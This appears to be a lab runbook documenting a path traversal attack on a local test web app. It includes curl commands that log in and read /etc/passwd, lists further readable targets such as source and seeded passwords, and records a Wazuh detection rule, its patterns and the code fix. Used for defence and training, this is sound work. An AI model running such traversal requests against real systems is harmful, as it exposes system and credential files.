# Runbook -- Path traversal / LFI

## Tools used
- curl (sending HTTP requests with the session cookie)

## Commands executed
```
./attacks/scripts/path_traversal.sh
```
```
curl -s -c cookies.txt -X POST http://127.0.0.1:3000/login \
     -d "email=jdupont@supportdesk.local&password=User_123" -o /dev/null

curl -s -b cookies.txt \
     -H "X-Forwarded-For: 203.0.113.42" \
     "http://127.0.0.1:3000/kb/view?doc=../../../../../../etc/passwd"
```

## Observations
- The ../ sequences escape the public/kb directory.
- The server returned the content of /etc/passwd (list of system accounts).
- Confirms arbitrary file read: other targets are reachable the same way
  (../../app.js for the source code, ../../database/seed.js for the
  seeded cleartext passwords).
- The application stayed available during the attack.

## Wazuh alerts
| Rule | Level | Count | Description |
|-------|--------|--------|-------------|
| 100102 | 12 | 1 | Path traversal attempt detected in the query |

## Detection time
~1 second. This rule has no threshold: it fires on the very first
request containing a traversal pattern (../, ..\, %2e%2e, /etc/passwd).

## Exploited weakness
The doc parameter of /kb/view is concatenated directly into the file path
(path.join(..., 'public', 'kb', doc)) without any sanitization. The ../
sequences let an attacker read any file the server can access.
Fix: sanitize the input (path.basename), verify the resolved path stays
inside kb/ (startsWith), or use a whitelist of allowed documents.
